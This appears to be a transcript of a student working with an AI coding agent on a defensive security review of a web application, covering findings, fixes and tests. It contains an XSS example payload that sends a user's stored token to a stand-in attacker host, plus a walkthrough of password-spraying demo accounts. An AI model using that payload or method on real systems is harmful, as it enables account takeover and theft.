# Analiza bezbednosti cele aplikacije

Zapis razgovora studenta platformskog tima sa agentom (Claude Code) o analizi bezbednosti
cele aplikacije, backenda i frontenda, na grani `development` (commit `1ad583f`, 25. 12. 2026).
Pitanja studenta su navedena doslovno, a odgovori agenta onako kako su dati u razgovoru.

Propratni sadržaj je u istom direktorijumu:

- `inventar-endpointa.txt`: inventar svih endpointa (rezultat skripte ispod);
- `skripte/inventar-endpointa.py`: skripta koja pravi inventar iz kontrolera;
- `skripte/dokaz-nalaza.sh`: pozivi kojima su dokazani nalazi V1 i V2 i kontrolni pozivi,
  samo za lokalni razvoj.

Delovi koji počinju sa "Van baze znanja:" objašnjavaju pojmove koje baza znanja predmeta ne pokriva.

---

## 1. Šta analizirati

**Student:** Želim da sprovedemo analizu bezbjednosti kompletne aplikacije, backenda i
frontenda, kakva je sada na development grani. Ovo nije pregled jednog PR-a nego cijelog
rješenja. Prije analize mi treba tvoja pomoć da razumijem šta konkretno treba uzeti u obzir da
ova analiza bude dobra. Brine me da ako ostanemo na visokom nivou tvoja pažnja ode u pravcu koji
nije najbolji. Objasni šta konkretno ima smisla analizirati, kratko i bez previše teksta.

**Agent:**

Van baze znanja: pregled celog rešenja ne ide od razlike u kodu, kao pregled PR-a, nego od
**površine napada**. Prvo se pobroji sve do čega spoljni korisnik može da dođe, a tek onda se
svaka stavka proverava. Bez tog spiska pažnja ode na ono što je lako primetiti, a ne na ono što
je rizično.

**1. Inventar endpointa (najveća vrednost).** Za svaku akciju u svim `*.Api` kontrolerima i za
hub: ruta, `[Authorize]` i uloga, ko sme da je pozove, čiji resurs dira i gde se proverava
vlasništvo (agregat ili pomoćna metoda servisa).
- Projekat nema "fallback" politiku, pa je endpoint bez atributa otvoren svima.
- Bez `[Authorize]` su `ImageViewingController` (Exploration i Games) i `IdentityController`;
  proveriti da li je to svuda namerno.
- Glavno pitanje za svaku akciju: da li ID iz rute ili tela zahteva otvara tuđi resurs.

**2. Novac (Payment).**
- Cena se uvek računa na serveru.
- Ponovljen zahtev ne sme dvaput da naplati: `xmin`, poslovi u pozadini koji se izvršavaju bar
  jednom, kuponi i poklon kartice.
- Pozivi između modula: da li Payment pita Exploration i Games za ispravno stanje (proba veštine
  je ovde već našla propust na #77).

**3. Identitet i token.**
- Registracija uvek dodeljuje ulogu `explorer`; proveriti da li negde može da se dobije `administrator`.
- Token se čuva u `localStorage`, pa bi bilo koji XSS značio krađu naloga.
- `access_token` iz adrese prihvata se samo za `/hubs`.

**4. Produkcijska konfiguracija.**
- Seed demo podataka van razvoja, preko zastavice: da li nalozi sa `Password1!` mogu da završe u produkciji.
- Scalar i OpenAPI samo u razvoju.
- Tajne u `.env.production.example`, `deploy.yml` i Compose-u, ceo Caddy i Nginx lanac: HTTPS i zaglavlja.
- Ograničenje broja zahteva ne postoji nigde, pa je prijava otvorena za pogađanje lozinki.

**5. Klijent.**
- Prikaz sadržaja koji su napisali korisnici bez `[innerHTML]`.
- Šta se šalje u analitiku.
- Da nijedna provera prava ne postoji samo na klijentu.

**6. Zavisnosti i istorija.** `npm audit` (NuGet audit već postoji) i tajne u istoriji git-a.

**Šta preskočiti:** opšte OWASP liste bez veze sa kodom, teorijske napade na kriptografiju,
održivost i stil, prihvaćenu neatomičnost između modula, infrastrukturu van repozitorijuma.

**Kako da analiza bude dobra:** svaki sumnjiv nalaz dokazati **pozivom** ili integracionim
testom, a ne samo čitanjem koda. Rezultat je inventar plus spisak nalaza sa nivoima (kritično,
visoko, srednje).

---

## 2. Dva pojma pre analize

**Student:** Prije nego krenemo, objasni mi kratko na primjeru zašto je token u localStorage
opasan ako postoji XSS, i šta znači da endpoint bez atributa bude otvoren svima jer nema
fallback politike.

**Agent:**

Van baze znanja: oba pojma su iz oblasti bezbednosti veb aplikacija.

**Token u `localStorage` i XSS.** `core/auth` posle prijave čuva JWT u `localStorage`, a
`authInterceptor` ga odatle dodaje svakom zahtevu. Svaki JavaScript koji se izvrši na stranici
aplikacije može da pročita `localStorage`, ne samo naš kod.

Primer: neka Social jednog dana prikaže opis bloga kroz `[innerHTML]`, da bi radilo
formatiranje. Autor u opis upiše:

```html
<img src="x" onerror="fetch('https://napadac.example/?t=' + localStorage.getItem('<ključ tokena>'))">
```

Svaki turista koji otvori taj blog pošalje svoj token napadaču, a napadač zatim šalje zahteve kao
taj korisnik dok token ne istekne. XSS je sam po sebi propust, a token u `localStorage` pretvara
svaki XSS u preuzimanje naloga. Angular podrazumevano escape-uje `{{ }}`, pa opasnost nastaje
tek kada neko to zaobiđe (`[innerHTML]`, `bypassSecurityTrust*`).

**Endpoint bez atributa je otvoren svima.** ASP.NET proverava pravo pristupa samo gde mu se to
kaže. Akcija bez `[Authorize]`, na akciji ili na kontroleru, prima i zahtev bez tokena.
"Fallback" politika u `Program.cs` okreće podrazumevano ponašanje: svaki endpoint traži prijavu,
osim onih označenih sa `[AllowAnonymous]`. Projekat je nema.

Primer: student u Payment-u doda kontroler i zaboravi `[Authorize]`:

```cs
[HttpGet("wallets/{userId:guid}")]
public async Task<ActionResult<WalletDto>> Get(Guid userId) => await _queries.GetAsync(userId);
```

Bilo ko, bez naloga, pozove `GET /api/payment/wallets/<tuđi id>` i vidi tuđi novčanik. Build i
testovi prolaze ako niko nije napisao test sa neprijavljenim korisnikom. Sa fallback politikom
isti propust bi vratio 401, ali bi `login`, `register` i prikaz slika morali izričito da dobiju
`[AllowAnonymous]`; to je platformska odluka.

---

## 3. Analiza

**Student:** Dobro, pokreni analizu. Prvo napravi inventar endpointa iz tačke 1, pa provjeri
tačke 2 do 5. Tačku 6 preskoči. Za svaki nalaz napiši gdje je, nivo, zašto je problem i predlog
rješenja. Gdje možeš, nalaz dokaži integracionim testom ili pozivom, a ne samo čitanjem koda.
Nemoj mijenjati kod u repozitorijumu. Na kraju daj kratak spisak nalaza po nivou.

**Agent:** Analiziran je `development` (`1ad583f`), bez izmena koda. Dva glavna nalaza dokazana su
pozivima na lokalno pokrenut backend (`skripte/dokaz-nalaza.sh`); za dokaz je u lokalnoj bazi
napravljena privremena tura i proizvod, a zatim obrisani.

### 3.1 Inventar endpointa

Ceo inventar je u `inventar-endpointa.txt` (oko 50 kontrolera modula, tri platformska kontrolera
i hub `/hubs/notifications`).

| Grupa | Stanje |
|---|---|
| Bez `[Authorize]` | samo `IdentityController` (`login`, `register`) i prikaz slika (`[AllowAnonymous]`, tri modula); sve je namerno javno |
| `[Authorize]` bez uloge | prikaz tura, blogova, klubova, rang-liste, notifikacija, korpe |
| `explorer` | autorstvo tura, kupovina, igranje, praćenje |
| `administrator` | autorstvo i životni ciklus igara, uplate i storniranje, demo stranice platforme |
| Hub | `[Authorize]`, poruka ide na `Clients.User(id)` sa ID-jem sa servera |

Svaka akcija koja dira resurs po ID-ju proverava vlasnika, u agregatu (`Club`, `Blog`,
`GiftCard`, `UploadedImage`, `Notification`) ili u upitu/servisu (`GetByIdForOwnerAsync`,
`GetOwnedTourAsync`, `tour.AuthorId != authorId`).

Kontrolni pozivi su potvrdili da zaštita radi: neprijavljen korisnik koji traži svoj novčanik
dobija **401**, explorer koji otvori administratorsku listu turista **403**, a explorer2 koji
traži statistiku ili detalje ture koja pripada explorer1 **404**.

### 3.2 Nalazi

**V1. Prijava nema ograničenje pokušaja ni zaključavanje naloga. Nivo: visoko.**
- **Gde:** `Identity/Api/IdentityController.cs` (`Login`) i `Host.Api/Program.cs` (nema `AddRateLimiter`).
- **Dokaz:** 30 pogrešnih lozinki za `explorer1` dalo je 30 odgovora **401**, a ispravna lozinka
  odmah posle njih **200**.
- **Zašto je problem:** `CheckPasswordAsync` ne broji neuspele pokušaje, a ograničenje broja
  zahteva ne postoji, pa napadač može neograničeno da pogađa lozinke javno poznatih naloga, na
  primer demo naloga na serveru.
- **Ispravka:** brojanje neuspeha i zaključavanje naloga u Identity-ju, ograničenje za `login` i
  `register` u `Program.cs`, uz `ForwardedHeaders` iza Caddy-ja i Nginx-a (odeljak 5).

**V2. Tura koja je nacrt može da se kupi. Nivo: visoko.**
- **Gde:** `Exploration.Application/ExplorationApi.cs:46`, `GetUnavailableToursAsync`, koji vraća
  samo arhivirane ture (`TourReadRepository.GetArchivedIdsAsync`); Payment ga koristi u
  `ShoppingService` pri dodavanju u korpu i plaćanju.
- **Dokaz:** explorer1 je napravio turu u statusu `Draft`, a u bazi joj je dodat proizvod (stanje
  kada `PublishAsync` napravi proizvod, a čuvanje ture ne uspe). Za explorer2 je pregled te ture
  vratio **404**, ali je dodavanje u korpu vratilo **204**, plaćanje **200**, a u bazi je nastao
  token kupovine.
- **Zašto je problem:** turista plaća turu koja nije u prodaji i koju ne može da izvede. Isti
  propust je proba veštine `psw-bezbednosni-pregled` našla na #77.
- **Ispravka:** dogovor sa timom Exploration da nedostupne budu sve ture čiji status nije
  `Published`, kao što Games radi za potrage, i test u Payment koji odbija plaćanje ture u nacrtu.
  To je izmena kontrakta, pa ide kroz dogovor dva tima.

**S1. Nedostaju bezbednosna zaglavlja. Nivo: srednje.**
- **Gde:** `Caddyfile` i `frontend/nginx.conf.template`; odgovor backenda nosi samo
  `Content-Type`, `Date` i `Server: Kestrel`.
- **Zašto je problem:** nema `Content-Security-Policy`, `X-Content-Type-Options`,
  `frame-ancestors`/`X-Frame-Options`, `Referrer-Policy` ni `Strict-Transport-Security`. Pošto je
  token u `localStorage`, CSP je glavna druga linija odbrane ako se pojavi XSS.
- **Ispravka:** `header` blok sa tim zaglavljima u `Caddyfile`, bez zaglavlja `Server`.

**S2. Odjava ne poništava token. Nivo: srednje.**
- **Gde:** `frontend/src/app/core/auth/auth.ts:56`; odjava samo briše `localStorage`, a server nema opoziv tokena.
- **Zašto je problem:** ukraden token važi do isteka, iako se korisnik odjavio.
- **Ispravka:** rok od 60 minuta u produkciji (`compose.production.yaml`) drži rizik malim;
  dovoljno je zadržati kratak rok i dodati CSP iz S1. HttpOnly kolačić je veća izmena (CSRF).

Ispravka ranije tvrdnje: produkcija ne koristi 360 minuta iz `appsettings.json`, jer ga
pregazi `JWT_EXPIRATION_MINUTES=60` iz Compose-a.

### 3.3 Provereno, bez nalaza

- **Novac:** cena se računa na serveru, `ShownTotal` se samo poredi; poklon karticu može da
  iskoristi samo primalac; kupone i popuste vidi samo vlasnik; `xmin` na korpi i novčaniku
  sprečava dvostruko plaćanje; storno ne prolazi dvaput ni u minus.
- **Identitet:** registracija uvek dodeljuje ulogu `explorer`; poruka pri prijavi ne otkriva da li
  nalog postoji; u produkciji demo nalozi dobijaju lozinku iz tajni, a administrator dolazi iz `.env`.
- **JWT i hub:** provere tokena nisu isključene; `access_token` se prihvata samo za `/hubs`; Nginx ne loguje `/hubs`.
- **Produkcija:** Scalar i OpenAPI samo u razvoju; baza nema otvoren port; tajne iz `.env` i GitHub tajni; CORS ne postoji jer je sve na istom domenu.
- **Upload:** samo PNG, JPEG i WebP, prepoznati po sadržaju; SVG se ne prima.
- **Klijent:** nema `innerHTML` ni `bypassSecurityTrust`; analitika šalje samo `tour_id` i ulogu.

### 3.4 Napomene

- Slike su javne svakome ko zna njihov GUID, uključujući slike nacrta; GUID se ne može pogoditi.
- Simulator pozicije dozvoljava exploreru da sam postavi lokaciju; to je namerno, umesto GPS-a.
- `.env.production.example` ima `DEMO_CONTENT_ENABLED=true`, pa demo nalozi sa poznatim
  emailovima postoje na serveru; zbog V1 im `DEMO_PASSWORD` mora biti jak.

### 3.5 Spisak po nivou

| Nivo | Nalazi |
|---|---|
| Kritično | nema |
| Visoko | V1 prijava bez ograničenja i zaključavanja (dokazano); V2 kupovina ture u nacrtu (dokazano) |
| Srednje | S1 nema bezbednosnih zaglavlja; S2 odjava ne poništava token |

---

## 4. V1 detaljnije

**Student:** Najviše me zanima V1, prijava bez ograničenja pokušaja. Objasni mi detaljnije kako
bi napadač konkretno iskoristio ovaj propust na našem serveru, posebno za demo naloge, i zašto
nije dovoljno samo zaključavanje naloga ili samo ograničenje broja zahtjeva.

**Agent:**

Van baze znanja: napadi na prijavu i odbrana od njih nisu deo baze znanja.

### Kako bi napadač iskoristio propust

1. **Za demo naloge napadač već zna pola posla.** Emailovi demo naloga (`explorer1@explorer.dev`
   i ostali) su fiksni u `IdentityModuleInitializer` i u dokumentaciji, a ista lista se seeduje i
   na serveru kada je `DEMO_CONTENT_ENABLED=true`. Napadač pogađa samo `DEMO_PASSWORD`.
2. **Pogađa listom čestih lozinki.** Lozinke kao `Password1!`, `Demo2026!` ili `Explorer1!`
   zadovoljavaju politiku lozinki. Server ne broji neuspehe i ne usporava, pa svaki zahtev dobije
   odgovor 401 ili 200.
3. **Šta dobija kada pogodi:** novčanik demo explorera (novac može da prebaci sebi kupovinom
   poklon kartice za svoj nalog), recenzije i blogove u njegovo ime, a token mu važi 60 minuta i
   odjava ga ne poništava (S2). Ako pogodi i email administratora, dobija uplate proizvoljnih
   iznosa i upravljanje igrama.
4. **Za prave korisnike postoji dodatni korak.** Registracija sa postojećim emailom vraća poruku
   da je email zauzet, a `register` nema ograničenje. Napadač tako proverava listu emailova, pa
   na postojeće naloge proba po nekoliko čestih lozinki ("password spraying").
5. **Usput opterećuje server.** Provera lozinke (PBKDF2, 100.000 iteracija) je namerno skupa, pa
   hiljade pokušaja u minuti troše procesor.

### Zašto samo zaključavanje naloga nije dovoljno

- Napadač namerno zaključa demo naloge pred prezentaciju, pa niko ne može da se prijavi.
- "Spraying" sa jednom ili dve lozinke po nalogu nikad ne dostiže prag.
- Spori napad ide dalje: ako se nalog otključa posle 5 minuta, to je oko 1.400 pokušaja dnevno po nalogu.
- Ne štiti registraciju ni procesor.

### Zašto samo ograničenje broja zahteva nije dovoljno

- Kod nas bi naivno ograničenje pogodilo sve korisnike: zahtev ide kroz Caddy i Nginx, pa backend
  bez `ForwardedHeaders` vidi adresu Nginx kontejnera, a ne korisnika.
- Napadač raspodeli pokušaje na mnogo adresa, i svaka ostane ispod granice.
- Spori napad prolazi ispod granice: 10 zahteva u minuti je 14.400 pokušaja dnevno sa jedne adrese.

### Šta zajedno zatvara propust

| Mera | Šta zatvara |
|---|---|
| Ograničenje po pravom IP-u (`AddRateLimiter` + `ForwardedHeaders`) za `login` i `register` | brzo pogađanje, otkrivanje emailova i opterećenje procesora |
| Zaključavanje po nalogu, sa vremenskim istekom (5 promašaja → 15 minuta) | spori napad na jedan nalog sa mnogo adresa |
| Ista poruka za "email zauzet" kao za druge greške registracije | otkrivanje postojećih naloga |
| Jaka, dugačka `DEMO_PASSWORD`, nigde drugde upotrebljena | demo naloge, čiji su emailovi javni |
| Logovanje neuspelih prijava | da se napad uopšte primeti |

---

## 5. Rešenje u kodu i testovi

**Student:** Kako bi izgledalo rješenje u našem kodu? Pokaži mi primjer za zaključavanje naloga u
Identity modulu i za ograničenje broja zahtjeva u Program.cs, ali nemoj mijenjati fajlove. Kako
bismo integracionim testom provjerili da je problem riješen?

**Agent:** Fajlovi nisu menjani. Svi fajlovi koje primeri diraju (`Identity`, `Host.Api`,
`Shared.Tests`, `nginx.conf.template`) su platformski. Ograničenje broja zahteva je nov pojam za
projekat, ali ne i nova biblioteka (deo je ASP.NET Core-a), pa ga uvodi platformski tim kao svoju odluku.

Van baze znanja: zaključavanje naloga, ograničenje broja zahteva i prosleđena zaglavlja
(`X-Forwarded-For`) ne pokriva nijedna lekcija.

### 5.1 Zaključavanje naloga (Identity)

`Identity/Infrastructure/IdentityModuleExtensions.cs`:

```cs
services.AddIdentityCore<ApplicationUser>(options =>
    {
        options.User.RequireUniqueEmail = true;
        options.Lockout.AllowedForNewUsers = true;
        options.Lockout.MaxFailedAccessAttempts = 5;
        options.Lockout.DefaultLockoutTimeSpan = TimeSpan.FromMinutes(15);
    })
    .AddRoles<IdentityRole<Guid>>()
    .AddEntityFrameworkStores<IdentityModuleDbContext>();
```

`Identity/Api/IdentityController.cs`:

```cs
[HttpPost("login")]
public async Task<ActionResult<AccessTokenDto>> Login(LoginDto dto)
{
    var user = await _userManager.FindByEmailAsync(dto.Email);
    if (user is null || await _userManager.IsLockedOutAsync(user))
    {
        return InvalidCredentials();
    }

    if (!await _userManager.CheckPasswordAsync(user, dto.Password))
    {
        await _userManager.AccessFailedAsync(user);
        return InvalidCredentials();
    }

    await _userManager.ResetAccessFailedCountAsync(user);
    return new AccessTokenDto(_tokenFactory.CreateToken(user, await _userManager.GetRolesAsync(user)));
}

private ObjectResult InvalidCredentials() =>
    Problem(statusCode: StatusCodes.Status401Unauthorized, title: "Invalid email or password.");
```

- Zaključavanje se proverava pre lozinke, inače bi napadač i za vreme zaključavanja saznao kada je pogodio.
- Zaključan nalog dobija isti odgovor 401 kao pogrešna lozinka, da se ne otkrije da nalog postoji.
- Uspešna prijava briše brojač.

Postojeći korisnici, i demo nalozi, imaju `LockoutEnabled = true`, jer su napravljeni kroz `UserManager.CreateAsync`.

### 5.2 Ograničenje broja zahteva (`Host.Api/Program.cs`)

```cs
using System.Threading.RateLimiting;
using Microsoft.AspNetCore.HttpOverrides;
using Microsoft.AspNetCore.RateLimiting;

// Behind Caddy and Nginx the connection comes from Nginx; the client's address is in X-Forwarded-For.
// Trusting any proxy is safe only because the backend has no published port (compose.production.yaml).
builder.Services.Configure<ForwardedHeadersOptions>(options =>
{
    options.ForwardedHeaders = ForwardedHeaders.XForwardedFor | ForwardedHeaders.XForwardedProto;
    options.ForwardLimit = 2;
    options.KnownIPNetworks.Clear();
    options.KnownProxies.Clear();
});

var signInPermitLimit = builder.Configuration.GetValue("RateLimiting:SignInPermitLimit", 10);
builder.Services.AddRateLimiter(options =>
{
    options.RejectionStatusCode = StatusCodes.Status429TooManyRequests;
    options.AddPolicy("sign-in", context => RateLimitPartition.GetFixedWindowLimiter(
        context.Connection.RemoteIpAddress?.ToString() ?? "unknown",
        _ => new FixedWindowRateLimiterOptions
        {
            PermitLimit = signInPermitLimit,
            Window = TimeSpan.FromMinutes(1),
            QueueLimit = 0
        }));
});

// ...
var app = builder.Build();

app.UseForwardedHeaders();
app.UseMiddleware<ExceptionHandlingMiddleware>();
// ...
app.UseAuthentication();
app.UseAuthorization();
app.UseRateLimiter();

app.MapControllers();
```

`IdentityController`:

```cs
[HttpPost("register")]
[EnableRateLimiting("sign-in")]
public async Task<ActionResult<AccessTokenDto>> Register(RegisterDto dto) { ... }

[HttpPost("login")]
[EnableRateLimiting("sign-in")]
public async Task<ActionResult<AccessTokenDto>> Login(LoginDto dto) { ... }
```

`frontend/nginx.conf.template`, da backend vidi pravog klijenta:

```nginx
proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
proxy_set_header X-Forwarded-Proto $scheme;
```

Bez `UseForwardedHeaders` i ove linije svi zahtevi bi delili isto ograničenje, pa bi jedan
napadač zaključao prijavu svima.

### 5.3 Integracioni testovi (`Identity.Tests`)

Seed-ovi: svaka varijacija stanja je nova instanca u `UserSeed`. Postojeće instance nemaju
`LockoutEnabled`, pa je podrazumevano `false`, a tada `AccessFailedAsync` nikad ne zaključa nalog.

```cs
public static readonly ApplicationUser ExplorerOneFailureFromLockout = new()
{
    Id = Guid.Parse("..."),
    UserName = "almostlocked", NormalizedUserName = "ALMOSTLOCKED",
    Email = "almostlocked@test.com", NormalizedEmail = "ALMOSTLOCKED@TEST.COM",
    PasswordHash = Hasher.HashPassword(null!, Password),
    SecurityStamp = "...",
    LockoutEnabled = true,
    AccessFailedCount = 4
};

public static readonly ApplicationUser LockedOutExplorer = new()
{
    // ... isto, sa svojim Id, imenom i emailom
    LockoutEnabled = true,
    LockoutEnd = new DateTimeOffset(2100, 1, 1, 0, 0, 0, TimeSpan.Zero)
};
```

Testovi zaključavanja, svaki sa jednim zahtevom:

```cs
[Fact]
public async Task Account_is_locked_after_too_many_wrong_passwords()
{
    var client = Factory.CreateClient();
    var request = new LoginDto(UserSeed.ExplorerOneFailureFromLockout.Email!, "WrongPassword1!");

    var response = await client.PostAsJsonAsync("/api/identity/login", request);

    response.StatusCode.Should().Be(HttpStatusCode.Unauthorized);
    using var context = Factory.CreateContext<IdentityModuleDbContext>();
    var user = context.Users.Single(user => user.Id == UserSeed.ExplorerOneFailureFromLockout.Id);
    user.LockoutEnd.Should().BeAfter(DateTimeOffset.UtcNow);
}

[Fact]
public async Task Locked_out_user_cannot_log_in_even_with_the_right_password()
{
    var client = Factory.CreateClient();
    var request = new LoginDto(UserSeed.LockedOutExplorer.Email!, UserSeed.Password);

    var response = await client.PostAsJsonAsync("/api/identity/login", request);

    response.StatusCode.Should().Be(HttpStatusCode.Unauthorized);
}

[Fact]
public async Task Successful_login_forgets_earlier_wrong_passwords()
{
    var client = Factory.CreateClient();
    var request = new LoginDto(UserSeed.ExplorerOneFailureFromLockout.Email!, UserSeed.Password);

    var response = await client.PostAsJsonAsync("/api/identity/login", request);

    response.StatusCode.Should().Be(HttpStatusCode.OK);
    using var context = Factory.CreateContext<IdentityModuleDbContext>();
    context.Users.Single(user => user.Id == UserSeed.ExplorerOneFailureFromLockout.Id)
        .AccessFailedCount.Should().Be(0);
}
```

Drugi test je onaj koji danas pada: poziv sa 30 promašaja pokazao je da ispravna lozinka prolazi.

Test ograničenja broja zahteva traži dve odluke platformskog tima:

- U testovima sve dolazi sa iste adrese, pa `ExplorerApiFactory` u `ConfigureWebHost` treba da
  postavi visoku granicu (`builder.UseSetting("RateLimiting:SignInPermitLimit", "10000")`), da
  ostali testovi ne udare u ograničenje.
- Test ima dva zahteva, jer stanje ograničenja postoji samo u memoriji i ne može da se seeduje.
  To je izuzetak od pravila "jedan zahtev u Act-u", pa ga treba zapisati u `backend/AGENTS.md`.

```cs
[Fact]
public async Task Too_many_sign_in_attempts_from_one_address_are_refused()
{
    using var limited = Factory.WithWebHostBuilder(builder =>
        builder.UseSetting("RateLimiting:SignInPermitLimit", "1"));
    var client = limited.CreateClient();
    var request = new LoginDto(UserSeed.Explorer.Email!, "WrongPassword1!");
    await client.PostAsJsonAsync("/api/identity/login", request);

    var response = await client.PostAsJsonAsync("/api/identity/login", request);

    response.StatusCode.Should().Be((HttpStatusCode)429);
}
```

Test ne može da proveri da li `ForwardedHeaders` radi iza Caddy-ja i Nginx-a. To se proverava
ručno na serveru: posle deset pokušaja sa jedne adrese stiže 429, a prijava sa druge adrese i dalje
radi. Ako i druga adresa dobije 429, adrese se ne prosleđuju, pa sva ograničenja važe zajedno.
